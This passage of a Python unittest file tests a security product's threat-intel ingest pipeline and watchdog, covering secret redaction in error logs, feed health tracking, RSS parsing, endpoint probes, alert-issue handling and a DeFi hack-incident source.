        self.assertNotIn("defghijkl-tail", raw)
        self.assertIn("ValueError", raw)

    def test_a_multiline_secret_is_redacted_line_by_line(self) -> None:
        self.ic.reset_fetch_log()
        with patch.dict(os.environ, {"SOME_PRIVATE_KEY": "-----BEGIN KEY-----\nabcdef123456\n-----END KEY-----"}):
            self.ic.note_fetch(False, "failed near abcdef123456 here")
        self.assertNotIn("abcdef123456", self.ic.fetch_log()["errors"][0])

    def test_recorded_errors_drop_url_query_strings(self) -> None:
        self.ic.reset_fetch_log()
        self.ic.note_fetch(False, "https://api.example/v1/items?apiKey=abc123SECRET&page=2: HTTP Error 401: Unauthorized")
        msg = self.ic.fetch_log()["errors"][0]
        self.assertNotIn("abc123SECRET", msg)
        self.assertIn("https://api.example/v1/items", msg)
        self.assertIn("HTTP Error 401", msg)

    def test_abuse_ch_key_is_stripped_and_never_reaches_the_state_file(self) -> None:
        result, seen = self._abuse("k-newline-key\n", status=410, body=b"Gone")
        self.assertEqual([s["auth"] for s in seen], ["k-newline-key"],
                         "a trailing newline in the secret must not reach the header")
        self.assertFalse(result["ok"])
        raw = (self.tmp / "state" / "abuse_ch.json").read_text()
        self.assertNotIn("k-newline-key", raw)

    def test_newsletter_unreachable_bucket_is_a_failure_not_an_empty_inbox(self) -> None:
        import ingest_sources  # type: ignore[import-not-found]

        class DeadS3:
            def get_paginator(self, _name: str):
                raise RuntimeError("InvalidAccessKeyId: the AWS Access Key Id does not exist")

        fake_boto3 = type("B", (), {"client": staticmethod(lambda *a, **k: DeadS3())})
        env = {"NEWSLETTER_AWS_KEY_ID": "AKIDTEST", "NEWSLETTER_AWS_SECRET": "x", "ANTHROPIC_API_KEY": ""}
        with patch.dict(sys.modules, {"boto3": fake_boto3}), patch.dict(os.environ, env):
            result = self.runner.run_source("newsletter")
        self.assertFalse(result["ok"])
        self.assertIn("InvalidAccessKeyId", result["reason"])
        st = json.loads((self.tmp / "state" / "newsletter.json").read_text())
        self.assertIsNone(st.get("last_successful_fetch"))
        self.assertEqual(st["consecutive_failures"], 1)


class WatchdogIngestHealthTests(unittest.TestCase):
    def _health(self, states: dict[str, dict], hours_old: float = 0.0) -> list[str]:
        import datetime
        import watchdog  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            for name, st in states.items():
                (d / f"{name}.json").write_text(json.dumps(st))
            escalations: list[str] = []
            now = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=hours_old)
            watchdog.check_ingest_health(escalations, now=now, state_dir=d)
        return escalations

    @staticmethod
    def _ago(hours: float) -> str:
        import datetime

        return (datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(hours=hours)).isoformat()

    def test_healthy_sources_raise_nothing(self) -> None:
        self.assertEqual(self._health({"kev": {"last_successful_fetch": self._ago(1), "consecutive_failures": 0}}), [])

    def test_repeated_failures_escalate_with_the_last_error(self) -> None:
        out = self._health({"abuse_ch": {"consecutive_failures": 5, "last_error": "https://x: HTTP Error 410: Gone",
                                         "last_successful_fetch": self._ago(1)}})
        self.assertEqual(len(out), 1, out)
        self.assertIn("abuse_ch", out[0])
        self.assertIn("5 consecutive failures", out[0])
        self.assertIn("410", out[0])

    def test_two_failures_are_not_yet_an_escalation(self) -> None:
        self.assertEqual(self._health({"x": {"consecutive_failures": 2, "last_error": "e"}}), [])

    def test_a_source_that_has_not_fetched_for_days_escalates(self) -> None:
        out = self._health({"ghsa": {"last_successful_fetch": self._ago(100)}})
        self.assertEqual(len(out), 1, out)
        self.assertIn("no successful fetch for 100h", out[0])

    def test_naive_and_z_timestamps_are_both_understood(self) -> None:
        naive = self._ago(100).split("+")[0]
        z = self._ago(100).replace("+00:00", "Z")
        self.assertEqual(len(self._health({"a": {"last_successful_fetch": naive}})), 1)
        self.assertEqual(len(self._health({"b": {"last_successful_fetch": z}})), 1)

    def test_a_deliberately_unconfigured_source_does_not_page(self) -> None:
        out = self._health({"abuse_ch": {"status": "skipped — ABUSECH_AUTH_KEY not configured",
                                         "last_successful_fetch": self._ago(1200)}})
        self.assertEqual(out, [])

    def test_the_commercial_feed_stub_is_ignored(self) -> None:
        self.assertEqual(self._health({"partner_feed": {"last_successful_fetch": self._ago(3000)}}), [])

    def test_a_corrupt_state_file_is_reported_not_crashed_on(self) -> None:
        import watchdog  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "broken.json").write_text("{not json")
            out: list[str] = []
            watchdog.check_ingest_health(out, state_dir=Path(td))
        self.assertEqual(len(out), 1, out)
        self.assertIn("unreadable", out[0])


class RunnerIntegrationTests(unittest.TestCase):
    _FIXTURE = ROOT / "checks" / "community" / "proposed" / "700-cve-2026-9999-strict.sh"
    _created_fixture: bool = False

    @classmethod
    def setUpClass(cls) -> None:
        cls._created_fixture = not cls._FIXTURE.is_file()
        if cls._created_fixture:
            cls._FIXTURE.parent.mkdir(parents=True, exist_ok=True)
            cls._FIXTURE.write_text(
                "#!/bin/bash\n"
                ": <<'PRESTON_META'\n"
                "schema_version: 1\n"
                "id: P-700\n"
                "name: CVE-2026-9999 strict detection\n"
                "category: code-scan\n"
                "severity: high\n"
                "languages: any\n"
                "min_tier: free\n"
                "provenance: auto\n"
                "version: 0.1.0\n"
                "PRESTON_META\n"
                'hits=$(grep -rn "CVE-2026-9999" "${SOURCE_DIR:-.}" 2>/dev/null || true)\n'
                'if [[ -n "$hits" ]]; then\n'
                '    record "FAIL" "P-700" "found CVE-2026-9999 reference"\n'
                'else\n'
                '    record "PASS" "P-700" "no CVE-2026-9999 reference"\n'
                'fi\n'
            )

    @classmethod
    def tearDownClass(cls) -> None:
        if cls._created_fixture and cls._FIXTURE.is_file():
            cls._FIXTURE.unlink()

    def test_provenance_auto_routes_to_subshell(self) -> None:
        """Smoke test: a check with provenance:auto runs through the
        subshell-isolated path. Verifies preston-check.sh's run_check()
        function picks up the metadata correctly."""
        result = subprocess.run(
            ["./preston-check.sh", "--check", "700-cve-2026-9999-strict", "--include-proposed"],
            capture_output=True,
            text=True,
            cwd=ROOT,
            timeout=300,  # hang guard, not a speed assertion: startup took 25-48s on a loaded machine (OPEN_ITEMS row 24)
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("P-700", result.stdout)


class WatchdogRerunTests(unittest.TestCase):
    """The 2026-08-31 promotion-PR race produced failed runs with zero jobs.
    rerun-failed-jobs refuses those with 403 — there is no failed job to retry —
    which left the very zero-step class the watchdog exists to heal permanently
    unhealable, escalating three phantom failures every six hours."""

    def _rerun(self, responses: dict[str, int]) -> tuple[tuple[bool, str], list[str]]:
        import watchdog  # type: ignore[import-not-found]

        calls: list[str] = []

        def fake_gh(path: str, method: str = "GET", body: dict | None = None):
            calls.append(path)
            for suffix, status in responses.items():
                if path.endswith(suffix):
                    return status, None
            raise AssertionError(f"unexpected call: {path}")

        with patch.object(watchdog, "_gh", fake_gh):
            return watchdog.rerun_failed({"id": 42}), calls

    def test_zero_job_run_falls_back_to_full_rerun(self) -> None:
        (ok, msg), calls = self._rerun({"/rerun-failed-jobs": 403, "/rerun": 201})
        self.assertTrue(ok, msg)
        self.assertIn("full re-run", msg)
        self.assertEqual(len(calls), 2, calls)
        self.assertTrue(calls[1].endswith("/rerun"), calls)

    def test_failed_jobs_endpoint_preferred_when_it_works(self) -> None:
        (ok, msg), calls = self._rerun({"/rerun-failed-jobs": 201})
        self.assertTrue(ok, msg)
        self.assertEqual(msg, "re-run queued")
        self.assertEqual(len(calls), 1, "full re-run must not fire when jobs were retried")

    def test_both_endpoints_refused_reports_both_statuses(self) -> None:
        (ok, msg), _ = self._rerun({"/rerun-failed-jobs": 403, "/rerun": 404})
        self.assertFalse(ok)
        self.assertIn("403", msg)
        self.assertIn("404", msg)


class WatchdogEndpointTests(unittest.TestCase):
    """get.preston-check.com served a *.github.io certificate for months and the
    sign-in e-mail path was dead for eight days while every workflow stayed
    green: run outcomes cannot see a public endpoint. The probes can."""

    _OK = {
        "https://preston-check.com/": (200, b"<html>"),
        "https://get.preston-check.com/install.sh": (200, b"#!/bin/sh\necho hi\n"),
        "https://app.preston-check.com/": (200, b"<html>"),
        "https://admin.preston-check.com/": (302, b""),
        "https://preston-check-auth.preston-check-edge.workers.dev/request-code":
            (200, b'{"sent":true,"via":"ses"}'),
    }

    def _check(self, overrides: dict | None = None, include_mutating: bool = True):
        import watchdog  # type: ignore[import-not-found]

        answers = {**self._OK, **(overrides or {})}
        probed: list[str] = []

        def fake_probe(url: str, **_kw):
            probed.append(url)
            answer = answers[url]
            if isinstance(answer, Exception):
                raise answer
            return answer

        escalations: list[str] = []
        watchdog.check_public_endpoints(escalations, include_mutating, probe=fake_probe)
        return escalations, probed

    def test_all_healthy_raises_nothing(self) -> None:
        escalations, probed = self._check()
        self.assertEqual(escalations, [])
        self.assertEqual(len(probed), 5)

    def test_tls_failure_names_the_host_and_the_reason(self) -> None:
        import ssl
        import urllib.error

        err = urllib.error.URLError(ssl.SSLCertVerificationError("certificate verify failed"))
        escalations, _ = self._check({"https://get.preston-check.com/install.sh": err})
        self.assertEqual(len(escalations), 1, escalations)
        self.assertIn("install host unreachable", escalations[0])
        self.assertIn("get.preston-check.com", escalations[0])
        self.assertIn("certificate verify failed", escalations[0])

    def test_installer_that_is_not_a_script_is_unhealthy(self) -> None:
        escalations, _ = self._check({"https://get.preston-check.com/install.sh": (200, b"<html>404</html>")})
        self.assertEqual(len(escalations), 1, escalations)
        self.assertIn("not a shell script", escalations[0])

    def test_signin_that_could_not_send_is_unhealthy(self) -> None:
        url = "https://preston-check-auth.preston-check-edge.workers.dev/request-code"
        escalations, _ = self._check({url: (200, b'{"sent":false,"via":"ses-error"}')})
        self.assertEqual(len(escalations), 1, escalations)
        self.assertIn("sign-in e-mail unhealthy", escalations[0])
        self.assertIn("could not send", escalations[0])

    def test_access_gated_portal_redirect_is_healthy_but_a_5xx_is_not(self) -> None:
        escalations, _ = self._check({"https://admin.preston-check.com/": (403, b"")})
        self.assertEqual(escalations, [])
        escalations, _ = self._check({"https://admin.preston-check.com/": (502, b"")})
        self.assertEqual(len(escalations), 1, escalations)

    def test_dry_run_skips_the_probe_that_writes(self) -> None:
        escalations, probed = self._check(include_mutating=False)
        self.assertEqual(escalations, [])
        self.assertNotIn("https://preston-check-auth.preston-check-edge.workers.dev/request-code", probed)
        self.assertEqual(len(probed), 4)


class WatchdogAlertIssueTests(unittest.TestCase):
    """The alert e-mail hangs on one IAM key. When it died the watchdog kept
    detecting problems and told nobody. The issue channel notifies through
    GitHub instead, and must open, refresh and close itself without echoing."""

    def _sync(self, open_issues: list, escalations: list, email_ok: bool):
        import watchdog  # type: ignore[import-not-found]

        calls: list[tuple[str, str, dict | None]] = []

        def fake_gh(path: str, method: str = "GET", body: dict | None = None):
            calls.append((method, path, body))
            if method == "GET":
                return 200, open_issues
            if method == "POST" and path.endswith("/issues"):
                return 201, {"number": 99}
            return 200, {}

        with patch.object(watchdog, "_gh", fake_gh):
            note = watchdog.sync_alert_issue("REPORT TEXT", escalations, email_ok)
        return note, [c for c in calls if c[0] != "GET"]

    def test_opens_an_issue_when_problems_exist_and_the_email_failed(self) -> None:
        note, writes = self._sync([], ["a problem"], email_ok=False)
        self.assertEqual(note, "alert issue #99 opened")
        self.assertEqual(len(writes), 1, writes)
        method, path, body = writes[0]
        self.assertEqual((method, path.endswith("/issues")), ("POST", True))
        self.assertEqual(body["labels"], ["watchdog-alert"])
        self.assertIn("REPORT TEXT", body["body"])

    def test_refreshes_the_existing_issue_instead_of_opening_another(self) -> None:
        note, writes = self._sync([{"number": 7}], ["a problem"], email_ok=False)
        self.assertEqual(note, "alert issue #7 updated")
        self.assertEqual([w[0] for w in writes], ["PATCH"], writes)

    def test_pull_requests_are_not_mistaken_for_the_alert_issue(self) -> None:
        note, _ = self._sync([{"number": 5, "pull_request": {}}], ["a problem"], email_ok=False)
        self.assertEqual(note, "alert issue #99 opened")

    def test_closes_the_issue_once_the_email_is_delivering_again(self) -> None:
        note, writes = self._sync([{"number": 7}], ["a problem"], email_ok=True)
        self.assertEqual(note, "closed 1 alert issue(s)")
        self.assertEqual([w[0] for w in writes], ["POST", "PATCH"], writes)
        self.assertEqual(writes[1][2]["state"], "closed")

    def test_closes_the_issue_when_nothing_needs_attention(self) -> None:
        note, _ = self._sync([{"number": 7}], [], email_ok=True)
        self.assertEqual(note, "closed 1 alert issue(s)")

    def test_quiet_and_healthy_writes_nothing(self) -> None:
        note, writes = self._sync([], [], email_ok=True)
        self.assertIsNone(note)
        self.assertEqual(writes, [])


if __name__ == "__main__":
    unittest.main()


# ---------------------------------------------------------------------------------------------
# Threat-intel sources: the feed list, the parser, per-feed health and the DeFiLlama source.
# A probe of the 151 feeds then configured found 31 that produced nothing usable (closed, moved,
# returning an HTML page with HTTP 200). A feed that fails was only printed to stderr and skipped, so a
# dead feed was invisible, the same defect as the abuse_ch outage at feed granularity.
# ---------------------------------------------------------------------------------------------
class FeedListTests(unittest.TestCase):
    def setUp(self) -> None:
        import ingest_sources  # type: ignore[import-not-found]

        self.feeds = ingest_sources._RSS_FEEDS

    def test_names_are_unique_and_well_formed(self) -> None:
        import re

        names = [n for n, _ in self.feeds]
        self.assertEqual(len(names), len(set(names)), sorted({n for n in names if names.count(n) > 1}))
        for n in names:
            self.assertRegex(n, r"^[a-z0-9_]+$", n)

    def test_urls_are_https_and_unique(self) -> None:
        urls = [u for _, u in self.feeds]
        self.assertTrue(all(u.startswith("https://") for u in urls), [u for u in urls if not u.startswith("https://")])
        self.assertEqual(len(urls), len(set(urls)), sorted({u for u in urls if urls.count(u) > 1}))

    def test_feeds_that_are_closed_or_stale_for_over_a_year_are_gone(self) -> None:
        names = {n for n, _ in self.feeds}
        for dead in ("threatpost", "securityfocus", "assetnote"):
            self.assertNotIn(dead, names, f"{dead} stopped publishing and returns nothing")

    def test_repaired_feeds_use_the_working_url(self) -> None:
        by = dict(self.feeds)
        self.assertEqual(by["mandiant"], "https://cloudblog.withgoogle.com/topics/threat-intelligence/rss/")
        self.assertEqual(by["certik_medium"], "https://medium.com/feed/certik")
        self.assertEqual(by["oak_security"], "https://medium.com/feed/oak-security")

    def test_a_broken_original_is_dropped_when_a_working_twin_is_already_listed(self) -> None:
        # medium.com/slowmist/feed returns an HTML page; slowmist_2 is the working form of the same feed.
        by = dict(self.feeds)
        for broken, twin in (("slowmist", "slowmist_2"), ("peckshield", "peckshield_2")):
            self.assertNotIn(broken, by)
            self.assertIn(twin, by)

    def test_technique_and_exploit_sources_are_present(self) -> None:
        names = {n for n, _ in self.feeds}
        wanted = {
            # technique frameworks and detection content
            "mitre_attack", "sigma_rules", "nuclei_templates", "metasploit", "atomic_red_team", "lolbas", "loldrivers",
            # offensive research and exploit write-ups
            "watchtowr", "rapid7", "zdi_published", "greynoise", "exploitdb_git",
            # incidents and on-chain security
            "web3_going_great", "defihacklabs", "chainlight", "immunefi_medium", "trm_labs",
            # cloud, supply chain, AI agents
            "wiz", "datadog_seclabs", "socket", "stepsecurity", "reversinglabs", "aikido", "embracethered",
            # government advisories
            "cisa_ics", "ic3_psa", "canada_cyber",
        }
        self.assertEqual(sorted(wanted - names), [])


class FeedParseTests(unittest.TestCase):
    RSS2 = '<?xml version="1.0"?><rss version="2.0"><channel><item><title>A</title><link>https://x/a</link><guid>g1</guid><description>d1</description></item></channel></rss>'
    ATOM = ('<?xml version="1.0"?><feed xmlns="http://www.w3.org/2005/Atom"><entry><title>B</title>'
            '<link href="https://x/b"/><id>g2</id><summary>d2</summary></entry></feed>')
    RDF = ('<?xml version="1.0"?><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" '
           'xmlns="http://purl.org/rss/1.0/" xmlns:dc="http://purl.org/dc/elements/1.1/">'
           '<channel rdf:about="https://x/"><title>t</title></channel>'
           '<item rdf:about="https://x/c"><title>C</title><link>https://x/c</link><description>d3</description></item></rdf:RDF>')

    def _parse(self, text: str):
        import ingest_sources  # type: ignore[import-not-found]

        return ingest_sources._parse_feed(text)

    def test_rss_2_is_read(self) -> None:
        self.assertEqual(self._parse(self.RSS2), [("g1", "A", "d1", "https://x/a")])

    def test_atom_is_read(self) -> None:
        self.assertEqual(self._parse(self.ATOM), [("g2", "B", "d2", "https://x/b")])

    def test_rss_1_rdf_is_read(self) -> None:
        # JPCERT/CC publishes RSS 1.0. The previous parser found no items in it and said nothing.
        self.assertEqual(self._parse(self.RDF), [("https://x/c", "C", "d3", "https://x/c")])

    def test_an_html_page_is_not_a_feed(self) -> None:
        with self.assertRaises(ValueError):
            self._parse("<html><body>Just a moment...</body></html>")

    def test_malformed_xml_is_not_a_feed(self) -> None:
        with self.assertRaises(ValueError):
            self._parse("<rss><channel><item>")


class RssFeedHealthTests(unittest.TestCase):
    GOOD = ('<?xml version="1.0"?><rss version="2.0"><channel><item><title>Critical RCE exploit in payment gateway</title>'
            '<link>https://x/{n}</link><guid>g{n}</guid><description>A new exploit technique for ransomware</description></item></channel></rss>')

    def setUp(self) -> None:
        import ingest_common  # type: ignore[import-not-found]
        import ingest_sources  # type: ignore[import-not-found]

        self.ic, self.src = ingest_common, ingest_sources
        self.ic.reset_fetch_log()

    def _run(self, feeds, responses, state=None):
        def fake(url, headers=None, timeout=30):
            r = responses[url]
            if r is None:
                self.ic.note_fetch(False, f"{url}: HTTP Error 404: Not Found")
                return None, f"{url}: HTTP Error 404: Not Found"
            self.ic.note_fetch(True)
            return r, ""

        with patch.object(self.src, "_RSS_FEEDS", feeds), patch.object(self.src, "http_get_text_ex", fake):
            return self.src._rss_feeds_fetch(state or {})

    def test_health_is_recorded_per_feed(self) -> None:
        feeds = [("good", "https://g/feed"), ("dead", "https://d/feed")]
        records, st = self._run(feeds, {"https://g/feed": self.GOOD.format(n=1), "https://d/feed": None})
        self.assertEqual(len(records), 1)
        self.assertEqual(st["feeds"]["good"]["consecutive_failures"], 0)
        self.assertIsNotNone(st["feeds"]["good"]["last_ok"])
        self.assertEqual(st["feeds"]["dead"]["consecutive_failures"], 1)
        self.assertIn("404", st["feeds"]["dead"]["last_error"])
        self.assertIsNotNone(st["feeds"]["dead"]["failing_since"])
        self.assertEqual(st["feeds_summary"], {"configured": 2, "ok": 1, "failing": 1})

    def test_an_html_page_served_with_http_200_is_a_failed_feed_and_a_failed_request(self) -> None:
        feeds = [("blocked", "https://b/feed")]
        records, st = self._run(feeds, {"https://b/feed": "<html>Just a moment...</html>"})
        self.assertEqual(records, [])
        self.assertEqual(st["feeds"]["blocked"]["consecutive_failures"], 1)
        self.assertIn("not a feed", st["feeds"]["blocked"]["last_error"])
        log = self.ic.fetch_log()
        self.assertEqual((log["attempts"], log["failures"]), (1, 1), "an all-HTML run must read as a failed source")

    def test_failures_accumulate_keep_the_first_failure_time_and_a_recovery_resets_them(self) -> None:
        feeds = [("f", "https://f/feed")]
        _, s1 = self._run(feeds, {"https://f/feed": None})
        first = s1["feeds"]["f"]["failing_since"]
        _, s2 = self._run(feeds, {"https://f/feed": None}, s1)
        self.assertEqual(s2["feeds"]["f"]["consecutive_failures"], 2)
        self.assertEqual(s2["feeds"]["f"]["failing_since"], first)
        _, s3 = self._run(feeds, {"https://f/feed": self.GOOD.format(n=2)}, s2)
        self.assertEqual(s3["feeds"]["f"]["consecutive_failures"], 0)
        self.assertIsNone(s3["feeds"]["f"]["failing_since"])

    def test_a_feed_removed_from_the_list_drops_out_of_the_state(self) -> None:
        _, s1 = self._run([("a", "https://a/f"), ("b", "https://b/f")],
                          {"https://a/f": self.GOOD.format(n=3), "https://b/f": self.GOOD.format(n=4)})
        _, s2 = self._run([("a", "https://a/f")], {"https://a/f": self.GOOD.format(n=3)}, s1)
        self.assertEqual(sorted(s2["feeds"]), ["a"])

    def test_one_dead_feed_among_many_is_not_a_failed_source(self) -> None:
        feeds = [("a", "https://a/f"), ("b", "https://b/f")]
        with tempfile.TemporaryDirectory() as td, \
                patch.object(self.src, "_RSS_FEEDS", feeds), \
                patch.object(self.src, "http_get_text_ex", lambda url, headers=None, timeout=30: self._ex(url)), \
                patch.object(self.ic, "STATE_DIR", Path(td) / "state"), patch.object(self.ic, "QUEUE_DIR", Path(td) / "q"), \
                patch.object(self.ic, "BUDGET_FILE", Path(td) / "b.json"):
            import ingest_runner  # type: ignore[import-not-found]

            with patch.dict(ingest_runner.SOURCES, {"rss_feeds": {**ingest_runner.SOURCES["rss_feeds"]}}):
                result = ingest_runner.run_source("rss_feeds")
        self.assertTrue(result["ok"], result)

    def _ex(self, url):
        if url == "https://b/f":
            self.ic.note_fetch(False, f"{url}: HTTP Error 404")
            return None, "HTTP Error 404"
        self.ic.note_fetch(True)
        return self.GOOD.format(n=9), ""

    def _many(self, n: int, start: int = 0) -> str:
        items = "".join(
            f"<item><title>Critical RCE exploit in payment gateway {i}</title><link>https://x/{i}</link><guid>g{i}</guid>"
            f"<description>A new exploit technique for ransomware</description></item>" for i in range(start, start + n))
        return f'<?xml version="1.0"?><rss version="2.0"><channel>{items}</channel></rss>'

    def test_a_newly_listed_feed_does_not_flood_the_queue_with_its_back_catalogue(self) -> None:
        # The first run with 39 new feeds queued 2,203 candidates (one feed alone held 747 items). Raw volume is not
        # a cost problem (the correlator drops a proactive-only record unless a second source corroborates it), but a
        # years-old post can corroborate a new one by accident.
        feeds = [("brandnew", "https://n/feed")]
        records, st = self._run(feeds, {"https://n/feed": self._many(50)})
        self.assertEqual(len(records), self.src._RSS_NEW_FEED_BACKFILL)
        self.assertEqual({r["source_id"] for r in records}, {f"g{i}" for i in range(self.src._RSS_NEW_FEED_BACKFILL)})
        self.assertGreaterEqual(len(st["processed_ids"]), 50, "the whole back catalogue is marked seen")

    def test_after_the_first_run_every_new_item_is_emitted_not_just_the_first_few(self) -> None:
        feeds = [("f", "https://n/feed")]
        _, s1 = self._run(feeds, {"https://n/feed": self._many(50)})
        records, _ = self._run(feeds, {"https://n/feed": self._many(25, start=40)}, s1)
        self.assertEqual(len(records), 25 - 10, "g40..g49 were seen; g50..g64 are new")

    def test_a_feed_with_a_health_record_is_never_capped(self) -> None:
        feeds = [("known", "https://n/feed")]
        prior = {"feeds": {"known": {"consecutive_failures": 0, "failing_since": None}}}
        records, _ = self._run(feeds, {"https://n/feed": self._many(30)}, prior)
        self.assertEqual(len(records), 30)

    def test_feeds_are_fetched_concurrently_without_losing_counts(self) -> None:
        feeds = [(f"f{i}", f"https://h/{i}") for i in range(40)]
        responses = {f"https://h/{i}": (None if i % 5 == 0 else self.GOOD.format(n=100 + i)) for i in range(40)}
        _, st = self._run(feeds, responses)
        log = self.ic.fetch_log()
        self.assertEqual((log["attempts"], log["failures"]), (40, 8))
        self.assertEqual(st["feeds_summary"], {"configured": 40, "ok": 32, "failing": 8})


class DefiLlamaHacksTests(unittest.TestCase):
    NOW = 1796688000 + 3 * 86400  # three days after the newest fixture entry

    @staticmethod
    def _entry(i: int, days_ago: float, **kw):
        base = {"date": DefiLlamaHacksTests.NOW - int(days_ago * 86400), "name": f"Proto{i}", "classification": "Oracle Manipulation",
                "technique": "Spot Price Manipulation", "amount": 6850000, "chain": ["Terra2"], "targetType": "DeFi Protocol",
                "source": "https://x/post", "returnedFunds": None, "defillamaId": str(3000 + i), "language": "Rust",
                "description": "Two pools had their price oracles manipulated through a series of deposits and withdrawals."}
        base.update(kw)
        return base

    def setUp(self) -> None:
        import ingest_sources  # type: ignore[import-not-found]

        self.src = ingest_sources

    def _fetch(self, data, state=None):
        with patch.object(self.src, "http_get_json", return_value=data), patch.object(self.src, "_now_epoch", lambda: self.NOW):
            return self.src._defillama_hacks_fetch(state or {})

    def test_registered_as_a_proactive_source(self) -> None:
        import ingest_runner  # type: ignore[import-not-found]

        cfg = ingest_runner.SOURCES["defillama_hacks"]
        self.assertTrue(cfg["proactive"])
        self.assertIsNotNone(cfg["budget_usd_daily"])

    def test_a_record_carries_the_technique_amount_chain_and_description(self) -> None:
        records, _ = self._fetch([self._entry(1, 2)])
        self.assertEqual(len(records), 1)
        r = records[0]
        self.assertEqual(r["source"], "defillama_hacks")
        self.assertEqual(r["source_id"], "defillama:3001")
        self.assertIn("Spot Price Manipulation", r["title"])
        for fragment in ("6,850,000", "Terra2", "Oracle Manipulation", "price oracles manipulated"):
            self.assertIn(fragment, r["description"])
        self.assertEqual(r["languages"], ["Rust"])
        self.assertIn("https://x/post", r["references"])
        self.assertTrue(r["proactive"])

    def test_severity_follows_the_amount(self) -> None:
        recs, _ = self._fetch([self._entry(1, 1, amount=25_000_000), self._entry(2, 1, amount=2_000_000),
                               self._entry(3, 1, amount=900), self._entry(4, 1, amount=None)])
        self.assertEqual([r["severity"] for r in recs], ["critical", "high", "medium", "medium"])

    def test_the_first_run_does_not_backfill_the_whole_history(self) -> None:
        old = [self._entry(10 + i, 400 + i) for i in range(50)]
        recs, st = self._fetch(old + [self._entry(1, 5)])
        self.assertEqual([r["source_id"] for r in recs], ["defillama:3001"])
        self.assertGreaterEqual(len(st["processed_ids"]), 51, "history is marked seen so it is never emitted later")
        recs2, _ = self._fetch(old + [self._entry(1, 5)], st)
        self.assertEqual(recs2, [], "nothing is emitted twice")

    def test_a_new_incident_after_the_first_run_is_emitted_once(self) -> None:
        _, st = self._fetch([self._entry(1, 5)])
        recs, st2 = self._fetch([self._entry(1, 5), self._entry(2, 1)], st)
        self.assertEqual([r["source_id"] for r in recs], ["defillama:3002"])
        self.assertIsNotNone(st2.get("last_successful_fetch"))

    def test_only_a_labelled_incident_is_standalone(self) -> None:
        recs, _ = self._fetch([self._entry(1, 1), self._entry(2, 1, technique=None, classification=None)])
        self.assertTrue(recs[0]["standalone"])
        self.assertFalse(recs[1].get("standalone", False), "an unlabelled incident needs corroboration like any other")

    def test_an_unlabelled_incident_has_lower_confidence_than_a_labelled_one(self) -> None:
        recs, _ = self._fetch([self._entry(1, 1), self._entry(2, 1, technique=None, classification=None)])
        self.assertGreater(recs[0]["confidence"], recs[1]["confidence"])

    def test_an_unreachable_api_changes_nothing_and_does_not_advance_last_successful_fetch(self) -> None:
        recs, st = self._fetch(None, {"processed_ids": ["x"]})
        self.assertEqual(recs, [])
        self.assertNotIn("last_successful_fetch", st)

    def test_a_payload_that_is_not_a_list_is_not_trusted(self) -> None:
        recs, st = self._fetch({"error": "rate limited"})
        self.assertEqual(recs, [])
        self.assertNotIn("last_successful_fetch", st)

    def test_malformed_entries_are_skipped_not_fatal(self) -> None:
        recs, _ = self._fetch(["nope", {"name": "no date"}, {"date": "yesterday", "name": "x"}, self._entry(1, 1)])
        self.assertEqual([r["source_id"] for r in recs], ["defillama:3001"])


class WatchdogFeedHealthTests(unittest.TestCase):
    @staticmethod
    def _iso(days_ago: float) -> str:
        import datetime

        return (datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=days_ago)).isoformat()

    def _check(self, feeds: dict) -> list[str]:
        import watchdog  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "rss_feeds.json").write_text(json.dumps({"feeds": feeds}))
            out: list[str] = []
            watchdog.check_feed_health(out, state_dir=Path(td))
        return out

    def _feeds(self, ok: int, dead_long: int, dead_short: int = 0) -> dict:
        f = {f"ok{i}": {"consecutive_failures": 0, "failing_since": None} for i in range(ok)}
        f.update({f"dead{i}": {"consecutive_failures": 60, "failing_since": self._iso(30), "last_error": "HTTP Error 404"} for i in range(dead_long)})
        f.update({f"new{i}": {"consecutive_failures": 2, "failing_since": self._iso(1)} for i in range(dead_short)})
        return f

    def test_a_few_dead_feeds_are_not_an_escalation(self) -> None:
        self.assertEqual(self._check(self._feeds(ok=90, dead_long=5)), [])

    def test_a_quarter_of_the_feeds_dead_for_two_weeks_is_an_escalation_naming_some(self) -> None:
        out = self._check(self._feeds(ok=60, dead_long=40))
        self.assertEqual(len(out), 1, out)
        self.assertIn("40 of 100", out[0])
        self.assertIn("dead", out[0])

    def test_recent_failures_do_not_count_toward_the_threshold(self) -> None:
        self.assertEqual(self._check(self._feeds(ok=60, dead_long=0, dead_short=40)), [])

    def test_a_missing_state_file_is_not_an_escalation(self) -> None:
        import watchdog  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            out: list[str] = []
            watchdog.check_feed_health(out, state_dir=Path(td))
        self.assertEqual(out, [])


def _corr(cid: str, sources: list[str], conf: float = 0.7, *, standalone: bool = False,
          proactive_only: bool | None = None) -> dict:
    """A correlated.json candidate as correlator.py emits it."""
    return {
        "canonical_id": cid,
        "key_kind": "cve" if cid.upper().startswith("CVE-") else "sid",
        "merged_sources": list(sources),
        "composite_confidence": conf,
        "title": f"incident {cid}",
        "description": "d",
        "severity": "high",
        "cwe": [], "languages": [], "frameworks": [], "references": [],
        "proactive_only": standalone if proactive_only is None else proactive_only,
        "standalone_only": standalone,
    }


class ProvenanceTests(unittest.TestCase):
    """A candidate's provenance (which sources vouch for it) decides whether it ships as verified.
    It must come from the sidecar synthesize wrote for that exact file, never from matching ids
    against the filename, which can attribute one record's authoritative sources to another."""

    def setUp(self) -> None:
        os.environ.pop("ANTHROPIC_API_KEY", None)
        import orchestrate  # type: ignore[import-not-found]
        import synthesize  # type: ignore[import-not-found]

        self.synthesize, self.orchestrate = synthesize, orchestrate
        # Routing and provenance are under test here, with minimal fixtures; the lint gate has LintGateTests.
        patcher = patch.object(orchestrate, "_gate_lint", return_value={"pass": True, "reasons": []})
        patcher.start()
        self.addCleanup(patcher.stop)
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.tmp = Path(self._td.name)
        self.cands = self.tmp / "candidates"
        self.cands.mkdir()

    def _synthesize(self, record: dict) -> dict:
        with patch.object(self.synthesize, "CANDIDATES_DIR", self.cands):
